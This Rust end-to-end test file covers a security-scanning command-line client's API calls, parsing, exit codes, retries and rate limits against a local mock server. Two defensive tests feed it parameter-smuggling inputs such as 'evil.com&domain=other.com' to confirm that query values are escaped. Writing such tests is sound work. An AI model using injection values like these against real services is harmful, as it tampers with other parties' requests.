//! End-to-end tests: the real binary against a real socket. Each test pins a
//! behaviour that regressed against production at least once — the URL we call,
//! the shape we parse, and the exit code we hand back.

mod common;

use std::process::Output;

use common::*;

const WHOAMI_OK: &str =
    r#"{"message":"Hello, ACME!","organization":"ACME","plan":"pro","auth":"api_key"}"#;

// ── Authentication ────────────────────────────────────────────────────────

#[test]
fn whoami_reports_the_organization_for_a_valid_key() {
    let server = TestServer::start(|req| match req.route_path() {
        "/api/v1/" => json(WHOAMI_OK),
        _ => not_found(),
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["whoami"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(stdout(&out).contains("ACME"));
    assert!(stdout(&out).contains("pro"));
}

#[test]
fn whoami_rejects_a_key_the_api_answers_200_for() {
    // The API greets unknown keys with a 200 and a generic message, so the
    // status code alone cannot be trusted to mean "authenticated".
    let server = TestServer::start(|req| match req.route_path() {
        "/api/v1/" => {
            json(r#"{"message":"Hello! Please authenticate with an API key or session."}"#)
        }
        _ => not_found(),
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["whoami"]);

    assert_eq!(
        out.status.code(),
        Some(EXIT_AUTH),
        "stdout: {}",
        stdout(&out)
    );
    assert!(stderr(&out).to_lowercase().contains("not recognized"));
}

#[test]
fn every_request_carries_the_api_key_as_a_token_header() {
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = TempHome::with_key(&server.url, "mlab_secret");

    mlab(&home, &["whoami"]);

    let request = &server.requests()[0];
    assert_eq!(
        request.headers.get("authorization").map(String::as_str),
        Some("token mlab_secret")
    );
}

#[test]
fn commands_refuse_to_run_without_a_configured_key() {
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = TempHome::with_key(&server.url, "");

    let out = mlab(&home, &["whoami"]);

    assert_eq!(out.status.code(), Some(EXIT_AUTH));
    assert!(stderr(&out).contains("mlab login"));
    assert!(server.requests().is_empty(), "no call should be attempted");
}

// ── File upload ───────────────────────────────────────────────────────────

#[test]
fn file_upload_targets_the_site_root_not_the_api_prefix() {
    // `/upload/file` lives at the root; the API router has no `upload` route,
    // so prefixing it with /api/v1 makes every upload 404.
    let server = TestServer::start(|req| match req.route_path() {
        "/upload/file" => json(r#"{"success":true,"sha256":"deadbeef","job_launched":true}"#),
        _ => not_found(),
    });
    let home = TempHome::new(&server.url);
    let sample = home.path.join("sample.txt");
    std::fs::write(&sample, b"hello").unwrap();

    let out = mlab(&home, &["scan", "file", sample.to_str().unwrap()]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(server.routes(), vec!["POST /upload/file"]);
    assert!(stdout(&out).contains("deadbeef"));
}

#[test]
fn an_unreadable_file_is_an_error_not_a_panic() {
    let server = TestServer::start(|_| not_found());
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "file", "/nonexistent/nothing.bin"]);

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(
        !stderr(&out).contains("panicked"),
        "stderr: {}",
        stderr(&out)
    );
    assert!(server.requests().is_empty());
}

// ── Quotas ────────────────────────────────────────────────────────────────

#[test]
fn limits_render_remaining_against_the_total() {
    let server = TestServer::start(|req| {
        if req.route_path().starts_with("/api/v1/limit/") {
            let scan_type = req.route_path().rsplit('/').next().unwrap();
            json(&format!(
                r#"{{"scan_type":"{scan_type}","remaining":98,"total":100}}"#
            ))
        } else {
            not_found()
        }
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["limits", "domain"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(
        stdout(&out).contains("98 / 100"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn limits_query_every_scan_type_when_none_is_named() {
    let server = TestServer::start(|_| json(r#"{"scan_type":"x","remaining":1,"total":10}"#));
    let home = TempHome::new(&server.url);

    mlab(&home, &["limits"]);

    let routes = server.routes();
    for scan_type in ["domain", "ip", "file", "crypto"] {
        assert!(
            routes.contains(&format!("GET /api/v1/limit/{scan_type}")),
            "missing {scan_type} in {routes:?}"
        );
    }
}

#[test]
fn limits_raw_prints_only_the_remaining_count() {
    let server = TestServer::start(|_| json(r#"{"scan_type":"crypto","remaining":42,"total":50}"#));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["limits", "crypto", "--raw"]);

    assert!(out.status.success());
    assert_eq!(stdout(&out).trim(), "42");
}

#[test]
fn limits_surface_the_api_error_and_fail() {
    let server = TestServer::start(|_| error(401, "Unauthorized"));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["limits", "domain"]);

    assert_eq!(out.status.code(), Some(EXIT_AUTH));
    assert!(
        stderr(&out).contains("Unauthorized"),
        "stderr: {}",
        stderr(&out)
    );
}

#[test]
fn an_unknown_limit_type_is_rejected_before_any_call() {
    let server = TestServer::start(|_| not_found());
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["limits", "banana"]);

    assert_eq!(out.status.code(), Some(EXIT_ERROR));
    assert!(server.requests().is_empty());
}

// ── Crypto ────────────────────────────────────────────────────────────────

const BTC_ADDRESS: &str = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";
const CRYPTO_BTC: &str =
    r#"{"address":"x","chain":"BTC","chain_source":"detected","risk_score":0}"#;

#[test]
fn crypto_lets_the_api_detect_the_chain_when_none_is_given() {
    // Sending a chain overrides server-side classification, so a hardcoded
    // default would look up a BTC address on the wrong chain.
    let server = TestServer::start(|_| json(CRYPTO_BTC));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "crypto", BTC_ADDRESS]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let request = server.first_matching("/scan/crypto").expect("crypto call");
    assert!(!request.path.contains("chain="), "path: {}", request.path);
    assert!(request.path.contains(BTC_ADDRESS));
}

#[test]
fn crypto_forwards_an_explicit_chain() {
    let server = TestServer::start(|_| json(CRYPTO_BTC));
    let home = TempHome::new(&server.url);

    mlab(&home, &["scan", "crypto", BTC_ADDRESS, "--chain", "btc"]);

    let request = server.first_matching("/scan/crypto").expect("crypto call");
    assert!(request.path.contains("chain=btc"), "path: {}", request.path);
}

#[test]
fn crypto_reports_the_chain_the_api_resolved() {
    let server = TestServer::start(|_| json(CRYPTO_BTC));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "crypto", BTC_ADDRESS]);

    let rendered = stdout(&out);
    assert!(rendered.contains("BTC"), "stdout: {rendered}");
    assert!(rendered.contains("detected"), "stdout: {rendered}");
}

// ── Domain scan ───────────────────────────────────────────────────────────

const DOMAIN_RESULTS: &str = r#"{
  "status":"completed","domain":"example.com","scan_date":"2026-07-05 16:13:00 UTC",
  "results":{
    "subdomains":["www.example.com","api.example.com"],
    "subdomains_suspicious":[{"keyword":"admin","subdomain":"admin.example.com"}],
    "dns":{"resolve":[{"domain":"www.example.com","a":["93.184.216.34"],"aaaa":null,"cname":null}],
           "txt":{"raw":["v=spf1 -all"],"spf":"v=spf1 -all","dmarc":null,"dkim":[]}},
    "ssl":[],
    "files":{"security_txt":"","robots_txt":"User-agent: *"}
  }}"#;

/// A v2 report, `schema: "domain-report/2"`, with findings out of order so the
/// sort by severity is visible.
const DOMAIN_REPORT: &str = r#"{
  "schema":"domain-report/2","domain":"example.com","status":"completed",
  "scan_date":"2026-11-05 09:00:00","score":{"value":72,"grade":"C"},
  "findings":[
    {"severity":"low","title":"No BIMI record","section":"mail","block":"mail-bimi"},
    {"severity":"critical","title":"Subdomain takeover on old.example.com","section":"subdomains","block":"sub-takeover"},
    {"severity":"medium","title":"DMARC policy is none","section":"mail","block":"mail-dmarc"}
  ],
  "registration":{"found":true,"registrar":"Example Registrar","created":"1995-08-14","age_days":11000,
                  "expires":"2027-08-13","expires_in_days":281,"nameservers":["a.iana-servers.net"]},
  "dns":{"records":{"mx":[{"priority":10,"exchange":"mx.example.com"}],"ns":["a.iana-servers.net"],"caa":[]},
         "dnssec":{"status":"secure"},"caa":null,"txt":{"saas":[{"service":"Microsoft 365"}]},"dangling":{}},
  "mail":{"grade":"B","spf":{"present":true,"record":"v=spf1 -all"},"dmarc":{"present":true,"policy":"none"},
          "dkim":[{"selector":"selector1","present":true}],"bimi":{"present":false},"tls_rpt":{"present":false}},
  "web":{"http":{"reachable":true,"status":200,"final_url":"https://example.com/","server":"nginx",
                 "https_upgrade":true,"missing_security_headers":["content-security-policy"]},
         "tls":{"reachable":true,"protocol":"TLSv1.3","cert":{"issuer":"DigiCert","valid_to":"2027-01-01"},"days_remaining":57},
         "cve":{"total_cves":2,"kev_count":1,"max_cvss":9.8}},
  "certificates":{"history":{"cert_count":40,"currently_valid_count":3,"expired_count":37,"ca_count":2},"list":[]},
  "surface":{"subdomains":["www.example.com","api.example.com"],
             "suspicious":[{"keyword":"admin","subdomain":"admin.example.com"}],
             "web":{"checked":2,"reachable":2,"technologies":[{"name":"nginx","version":"1.25.3"}]},
             "takeover":{"candidates":[{"subdomain":"old.example.com","vulnerable":true}]},
             "typosquat":{"registered":[{"domain":"examp1e.com"}]}}
}"#;

fn domain_server(status_body: &'static str) -> TestServer {
    domain_server_with(status_body, DOMAIN_REPORT)
}

fn domain_server_with(status_body: &'static str, report: &'static str) -> TestServer {
    TestServer::start(move |req| match (req.method.as_str(), req.route_path()) {
        ("POST", "/api/v1/scan/domain") => json(r#"{"status":"success"}"#),
        ("GET", "/api/v1/scan/domain/status") => json(status_body),
        ("GET", "/api/v1/scan/domain/report") => json(report),
        ("GET", "/api/v1/scan/domain/results") => json(DOMAIN_RESULTS),
        _ => not_found(),
    })
}

#[test]
fn domain_scan_follows_to_completion_and_renders_the_report() {
    let server = domain_server(r#"{"status":"success"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let rendered = stdout(&out);
    assert!(rendered.contains("Domain Report"), "stdout: {rendered}");
    assert!(rendered.contains("72/100"), "stdout: {rendered}");
    for section in [
        "Findings (3)",
        "Registration",
        "DNS",
        "Mail",
        "Web",
        "Certificates",
        "Attack surface",
    ] {
        assert!(rendered.contains(section), "missing {section}: {rendered}");
    }
    assert!(rendered.contains("www.example.com"));
    assert!(rendered.contains("admin.example.com"));
    // Worst first, whatever order the server sent them in.
    let at = |t: &str| rendered.find(t).unwrap_or_else(|| panic!("{t} missing"));
    assert!(at("Subdomain takeover") < at("DMARC policy is none"));
    assert!(at("DMARC policy is none") < at("No BIMI record"));
    assert!(server
        .requests()
        .iter()
        .any(|r| r.route_path() == "/api/v1/scan/domain/report"));
    assert!(!server
        .routes()
        .iter()
        .any(|r| r.contains("/scan/domain/results")));
}

#[test]
fn domain_scan_errors_when_the_report_says_failed() {
    // The status route answers "success" for failed scans too: only the
    // report's own status tells them apart.
    let server = domain_server_with(
        r#"{"status":"success"}"#,
        r#"{"schema":"domain-report/2","domain":"example.com","status":"failed","score":null,"findings":[]}"#,
    );
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com"]);

    assert_eq!(
        out.status.code(),
        Some(EXIT_ERROR),
        "stdout: {}",
        stdout(&out)
    );
    assert!(stderr(&out).contains("failed"), "stderr: {}", stderr(&out));
}

#[test]
fn a_failed_report_still_prints_its_json_but_exits_non_zero() {
    let server = domain_server_with(
        r#"{"status":"success"}"#,
        r#"{"schema":"domain-report/2","domain":"example.com","status":"failed","score":null,"findings":[]}"#,
    );
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "domain", "example.com", "--json"]);

    assert_eq!(out.status.code(), Some(EXIT_ERROR));
    let parsed: serde_json::Value = serde_json::from_str(&stdout(&out)).expect("valid json");
    assert_eq!(parsed["status"], "failed");
}

#[test]
fn a_partial_report_renders_with_a_warning() {
    let server = domain_server_with(
        r#"{"status":"success"}"#,
        r#"{"schema":"domain-report/2","domain":"example.com","status":"partial","score":{"value":90,"grade":"A"},"findings":[]}"#,
    );
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "domain", "example.com"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("Partial scan"),
        "stderr: {}",
        stderr(&out)
    );
}

#[test]
fn legacy_reads_the_frozen_v1_results() {
    let server = domain_server(r#"{"status":"success"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com", "--legacy"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(stdout(&out).contains("Domain Scan Results"));
    assert!(
        stderr(&out).contains("Legacy v1"),
        "stderr: {}",
        stderr(&out)
    );
    assert!(server
        .requests()
        .iter()
        .any(|r| r.route_path() == "/api/v1/scan/domain/results"));
    assert!(!server
        .routes()
        .iter()
        .any(|r| r.contains("/scan/domain/report")));
}

#[test]
fn domain_scan_stops_when_the_scan_fails() {
    let server = domain_server(r#"{"status":"failed","message":"boom"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com"]);

    assert_eq!(
        out.status.code(),
        Some(EXIT_ERROR),
        "stdout: {}",
        stdout(&out)
    );
    assert!(stderr(&out).contains("failed"), "stderr: {}", stderr(&out));
    // It must give up rather than poll a dead scan until the timeout.
    let polls = server
        .routes()
        .iter()
        .filter(|r| r.contains("/scan/domain/status"))
        .count();
    assert_eq!(polls, 1, "routes: {:?}", server.routes());
}

#[test]
fn domain_scan_stops_on_a_client_error_while_polling() {
    let server = TestServer::start(|req| match (req.method.as_str(), req.route_path()) {
        ("POST", "/api/v1/scan/domain") => json(r#"{"status":"success"}"#),
        ("GET", "/api/v1/scan/domain/status") => error(401, "Unauthorized"),
        _ => not_found(),
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com"]);

    assert_eq!(out.status.code(), Some(EXIT_AUTH));
    assert!(
        stderr(&out).contains("Unauthorized"),
        "stderr: {}",
        stderr(&out)
    );
    assert!(stderr(&out).contains("mlab results domain example.com"));
}

#[test]
fn domain_scan_reports_a_rejected_launch_without_polling() {
    let server = TestServer::start(|req| match (req.method.as_str(), req.route_path()) {
        ("POST", "/api/v1/scan/domain") => {
            error(400, "Scan limit reached. Please try again later.")
        }
        _ => not_found(),
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com"]);

    assert_eq!(out.status.code(), Some(EXIT_QUOTA));
    assert!(
        stderr(&out).contains("Scan limit reached"),
        "stderr: {}",
        stderr(&out)
    );
    assert_eq!(server.routes(), vec!["POST /api/v1/scan/domain"]);
}

#[test]
fn no_follow_launches_the_scan_and_returns_immediately() {
    let server = domain_server(r#"{"status":"pending"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com", "--no-follow"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(server.routes(), vec!["POST /api/v1/scan/domain"]);
}

// ── Results ───────────────────────────────────────────────────────────────

#[test]
fn results_warn_when_a_completed_scan_carries_no_data() {
    // The status route answers "success" even for failed scans, so an empty
    // report is the only hint the user gets that nothing was produced.
    let server = TestServer::start(|_| {
        json(r#"{"status":"completed","domain":"example.com","scan_date":"","results":{}}"#)
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "domain", "example.com", "--legacy"]);

    assert!(
        stderr(&out).contains("Empty report"),
        "stderr: {}",
        stderr(&out)
    );
}

#[test]
fn results_json_passes_the_v2_report_through_untouched() {
    let server = TestServer::start(|_| json(DOMAIN_REPORT));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "domain", "example.com", "--json"]);

    assert!(out.status.success());
    let parsed: serde_json::Value = serde_json::from_str(&stdout(&out)).expect("valid json");
    assert_eq!(parsed["schema"], "domain-report/2");
    assert_eq!(parsed["surface"]["subdomains"][0], "www.example.com");
    assert_eq!(
        server.requests()[0].route_path(),
        "/api/v1/scan/domain/report"
    );
}

#[test]
fn legacy_results_json_passes_the_v1_payload_through_untouched() {
    let server = TestServer::start(|_| json(DOMAIN_RESULTS));
    let home = TempHome::new(&server.url);

    let out = mlab(
        &home,
        &["results", "domain", "example.com", "--legacy", "--json"],
    );

    assert!(out.status.success());
    let parsed: serde_json::Value = serde_json::from_str(&stdout(&out)).expect("valid json");
    assert_eq!(parsed["results"]["subdomains"][0], "www.example.com");
    assert_eq!(
        server.requests()[0].route_path(),
        "/api/v1/scan/domain/results"
    );
}

#[test]
fn results_json_is_accepted_before_the_sub_command_too() {
    let server = TestServer::start(|_| json(DOMAIN_REPORT));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "--json", "domain", "example.com"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    serde_json::from_str::<serde_json::Value>(&stdout(&out)).expect("valid json");
}

#[test]
fn file_results_are_fetched_by_hash() {
    let server = TestServer::start(|_| {
        json(
            r#"{"status":"completed","jobs_total":1,"jobs_completed":1,
                "file":{"sha256":"abc","md5":"d4","ssdeep":"3:tk:tk","filename":"x.png","size":70,
                        "mime_type":"image/png","created_at":"2026-07-05T16:13:54Z"},
                "analysis":[{"job_name":"exiftool","end_date":"2026-07-05T16:14:04+00:00","data":"File Type : PNG"}]}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "file", "abc"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let request = &server.requests()[0];
    assert_eq!(request.route_path(), "/api/v1/scan/file/results");
    assert!(request.path.contains("sha256=abc"));
}

// ── SSL ───────────────────────────────────────────────────────────────────

#[test]
fn ssl_reads_the_certificate_array() {
    let server = TestServer::start(|_| {
        json(
            r#"[{"common_name":"www.example.com","issuer_name":"C=US, O=DigiCert Inc",
                 "not_before":"2026-01-15T00:00:00","not_after":"2027-01-15T23:59:59",
                 "name_value":"www.example.com","serial_number":"01"}]"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["ssl", "example.com"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(stdout(&out).contains("www.example.com"));
    assert_eq!(server.requests()[0].route_path(), "/api/v1/domain/ssl");
}

#[test]
fn ssl_handles_a_domain_with_no_cached_certificates() {
    let server = TestServer::start(|_| json("[]"));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["ssl", "example.com"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(stdout(&out).to_lowercase().contains("no ssl certificates"));
}

// ── IP ────────────────────────────────────────────────────────────────────

#[test]
fn ip_lookup_renders_network_and_location() {
    let server = TestServer::start(|_| {
        json(
            r#"{"ip":"8.8.8.8","reserved":false,"isp":"Google LLC","org":"Google Public DNS",
                "as":"AS15169","city":"Mountain View","region":"California","country":"United States",
                "country_code":"US","continent":"North America","timezone":"America/Los_Angeles"}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "ip", "8.8.8.8"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let rendered = stdout(&out);
    assert!(rendered.contains("Google LLC"));
    assert!(rendered.contains("Mountain View"));
    assert!(server.requests()[0].path.contains("ip=8.8.8.8"));
}

#[test]
fn a_reserved_ip_is_labelled_rather_than_geolocated() {
    let server = TestServer::start(|_| {
        json(
            r#"{"ip":"10.0.0.1","reserved":true,"type":"Private","range":"10.0.0.0/8","rfc":"RFC1918"}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "ip", "10.0.0.1"]);

    assert!(out.status.success());
    assert!(stdout(&out).contains("RFC1918"), "stdout: {}", stdout(&out));
}

// ── CVE (vuln.mlab.sh, unauthenticated) ───────────────────────────────────

#[test]
fn cve_search_hits_the_cve_host_with_the_documented_parameters() {
    let server = TestServer::start(|_| {
        json(r#"{"cves":[],"total_results":0,"start_index":0,"results_per_page":0}"#)
    });
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "cve",
            "search",
            "openssl",
            "--severity",
            "HIGH",
            "--date-start",
            "2026-01-01",
            "--exact",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let path = &server.requests()[0].path;
    assert!(path.starts_with("/api/v1/cve?"), "path: {path}");
    assert!(path.contains("q=openssl"), "path: {path}");
    assert!(path.contains("severity=HIGH"), "path: {path}");
    assert!(path.contains("dateStart=2026-01-01"), "path: {path}");
    assert!(path.contains("exact=1"), "path: {path}");
}

#[test]
fn cve_detail_requests_the_identifier_path() {
    let server = TestServer::start(|_| json(r#"{"id":"CVE-2024-3094"}"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "cve",
            "detail",
            "CVE-2024-3094",
            "--json",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0].route_path(),
        "/api/v1/cve/CVE-2024-3094"
    );
}

#[test]
fn cve_commands_need_no_api_key() {
    let server = TestServer::start(|_| {
        json(r#"{"cves":[],"total_results":0,"start_index":0,"results_per_page":0}"#)
    });
    let home = TempHome::with_key("https://unused.example", "");

    let out = mlab(&home, &["--cve-hostname", &server.url, "cve", "latest"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(server.requests()[0].route_path(), "/api/v1/cve/latest");
}

// ── Error classification ──────────────────────────────────────────────────
// Production answers 400 for quota, maintenance and bad input alike, with the
// reason in the body. These pin the mapping from that reason to an exit code a
// script can branch on.

#[test]
fn maintenance_is_reported_as_maintenance() {
    let server = TestServer::start(|_| {
        error(
            400,
            "Service temporarily unavailable for maintenance. Please try again later.",
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "ip", "8.8.8.8"]);

    assert_eq!(out.status.code(), Some(EXIT_MAINTENANCE));
    assert!(stderr(&out).contains("maintenance"));
}

#[test]
fn malformed_input_and_a_missing_record_get_different_codes() {
    let invalid = TestServer::start(|_| error(400, "Provided domain is invalid."));
    let home = TempHome::new(&invalid.url);
    let out = mlab(&home, &["results", "domain", "nope"]);
    assert_eq!(
        out.status.code(),
        Some(EXIT_INPUT),
        "stderr: {}",
        stderr(&out)
    );

    let missing = TestServer::start(|_| error(400, "No scan found for the provided domain."));
    let home = TempHome::new(&missing.url);
    let out = mlab(&home, &["results", "domain", "example.com"]);
    assert_eq!(
        out.status.code(),
        Some(EXIT_NOT_FOUND),
        "stderr: {}",
        stderr(&out)
    );
}

#[test]
fn an_error_message_is_shown_instead_of_the_raw_json() {
    let server = TestServer::start(|_| error(400, "Provided domain is invalid."));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "domain", "nope"]);

    assert!(stderr(&out).contains("Provided domain is invalid."));
    assert!(
        !stderr(&out).contains(r#""error""#),
        "raw JSON leaked: {}",
        stderr(&out)
    );
}

#[test]
fn an_auth_failure_points_at_the_command_that_fixes_it() {
    let server = TestServer::start(|_| error(401, "Unauthorized"));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "ip", "8.8.8.8"]);

    assert_eq!(out.status.code(), Some(EXIT_AUTH));
    assert!(
        stderr(&out).contains("mlab login"),
        "stderr: {}",
        stderr(&out)
    );
}

// ── Transport resilience ──────────────────────────────────────────────────

#[test]
fn a_get_is_retried_when_the_server_faults() {
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;

    let calls = Arc::new(AtomicUsize::new(0));
    let seen = Arc::clone(&calls);
    let server = TestServer::start(move |_| {
        // Fail twice, then answer: a blip must not become the user's problem.
        if seen.fetch_add(1, Ordering::SeqCst) < 2 {
            status_json(500, r#"{"error":"upstream"}"#)
        } else {
            json(r#"{"ip":"8.8.8.8","reserved":false,"isp":"Google LLC"}"#)
        }
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "ip", "8.8.8.8"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(calls.load(Ordering::SeqCst), 3);
}

#[test]
fn a_scan_launch_is_never_replayed() {
    // Retrying a POST would spend the caller's quota a second time.
    let server = TestServer::start(|_| status_json(500, r#"{"error":"upstream"}"#));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com"]);

    assert!(!out.status.success());
    assert_eq!(server.routes(), vec!["POST /api/v1/scan/domain"]);
}

#[test]
fn a_rate_limit_with_a_short_retry_after_is_obeyed() {
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;

    let calls = Arc::new(AtomicUsize::new(0));
    let seen = Arc::clone(&calls);
    let server = TestServer::start(move |_| {
        if seen.fetch_add(1, Ordering::SeqCst) == 0 {
            error(429, "slow down").header("Retry-After", "1")
        } else {
            json(r#"{"ip":"8.8.8.8","reserved":false,"isp":"Google LLC"}"#)
        }
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "ip", "8.8.8.8"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(calls.load(Ordering::SeqCst), 2);
}

#[test]
fn a_long_rate_limit_is_reported_as_a_quota_problem() {
    let server = TestServer::start(|_| error(429, "slow down").header("Retry-After", "600"));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "ip", "8.8.8.8"]);

    assert_eq!(out.status.code(), Some(EXIT_QUOTA));
    assert!(stderr(&out).contains("600"), "stderr: {}", stderr(&out));
}

// ── Query escaping ────────────────────────────────────────────────────────

#[test]
fn values_are_escaped_before_they_reach_the_query_string() {
    let server = TestServer::start(|_| json(DOMAIN_REPORT));
    let home = TempHome::new(&server.url);

    mlab(&home, &["results", "domain", "evil.com&domain=other.com"]);

    let path = &server.requests()[0].path;
    assert!(path.contains("%26"), "path: {path}");
    // Exactly one parameter: the smuggled one must not survive.
    assert_eq!(path.matches("domain=").count(), 1, "path: {path}");
}

#[test]
fn the_hash_in_a_file_lookup_is_escaped_too() {
    let server = TestServer::start(|_| not_found());
    let home = TempHome::new(&server.url);

    mlab(&home, &["results", "file", "abc&x=1"]);

    assert!(server.requests()[0].path.contains("%26"));
}

// ── Status rendering ──────────────────────────────────────────────────────

#[test]
fn status_renders_a_badge_instead_of_dumping_json() {
    let server = TestServer::start(|_| json(r#"{"status":"scanning","message":"in progress"}"#));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["status", "domain", "example.com"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let rendered = stdout(&out);
    assert!(rendered.contains("scanning"), "stdout: {rendered}");
    assert!(
        !rendered.contains(r#""status""#),
        "raw JSON leaked: {rendered}"
    );
}

#[test]
fn status_still_offers_raw_json() {
    let server = TestServer::start(|_| json(r#"{"status":"success","message":"done"}"#));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["status", "domain", "example.com", "--json"]);

    assert!(out.status.success());
    let parsed: serde_json::Value = serde_json::from_str(&stdout(&out)).expect("valid json");
    assert_eq!(parsed["status"], "success");
}

// ── SSL ───────────────────────────────────────────────────────────────────

#[test]
fn an_empty_certificate_list_explains_that_a_scan_comes_first() {
    let server = TestServer::start(|_| json("[]"));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["ssl", "example.com"]);

    assert!(out.status.success());
    assert!(
        stdout(&out).contains("mlab scan domain example.com"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn an_expired_certificate_is_labelled_expired() {
    // Dated in the past on purpose: expiry must be computed against the clock,
    // never against a date baked into the binary.
    let server = TestServer::start(|_| {
        json(
            r#"[{"common_name":"old.example.com","issuer_name":"CN=Old CA",
                 "not_before":"2020-01-01T00:00:00","not_after":"2021-01-01T00:00:00",
                 "name_value":"old.example.com","serial_number":"01"}]"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["ssl", "example.com"]);

    assert!(stdout(&out).contains("expired"), "stdout: {}", stdout(&out));
}

#[test]
fn ssl_offers_raw_json_too() {
    let server = TestServer::start(|_| json("[]"));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["ssl", "example.com", "--json"]);

    assert!(out.status.success());
    assert_eq!(stdout(&out).trim(), "[]");
}

#[test]
fn the_domain_report_shows_the_certificates_it_already_received() {
    let server = TestServer::start(|_| {
        json(
            r#"{"status":"completed","domain":"example.com","scan_date":"2026-07-05 16:13:00 UTC",
                "results":{"subdomains":["www.example.com"],"subdomains_suspicious":[],
                "dns":{"resolve":[],"txt":{"raw":[],"spf":null,"dmarc":null,"dkim":[]}},
                "ssl":[{"common_name":"www.example.com","issuer_name":"C=US, O=DigiCert Inc, CN=DigiCert Global CA G2",
                        "not_before":"2026-01-15T00:00:00","not_after":"2099-01-15T23:59:59",
                        "name_value":"www.example.com","serial_number":"01"}],
                "files":{"security_txt":"","robots_txt":""}}}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "domain", "example.com", "--legacy"]);

    let rendered = stdout(&out);
    assert!(rendered.contains("SSL Certificates"), "stdout: {rendered}");
    assert!(
        rendered.contains("DigiCert Global CA G2"),
        "stdout: {rendered}"
    );
    // And it no longer sends the user elsewhere for data already on screen.
    assert!(
        !rendered.contains("are not shown here"),
        "stdout: {rendered}"
    );
}

// ── Upload rendering ──────────────────────────────────────────────────────

#[test]
fn an_upload_tells_the_user_how_to_read_the_results() {
    let server = TestServer::start(|_| {
        json(r#"{"success":true,"filename":"x.png","sha256":"deadbeef","job_launched":true}"#)
    });
    let home = TempHome::new(&server.url);
    let sample = home.path.join("sample.txt");
    std::fs::write(&sample, b"hello").unwrap();

    let out = mlab(&home, &["scan", "file", sample.to_str().unwrap()]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(
        stdout(&out).contains("mlab results file deadbeef"),
        "stdout: {}",
        stdout(&out)
    );
}

// ── Credentials ───────────────────────────────────────────────────────────

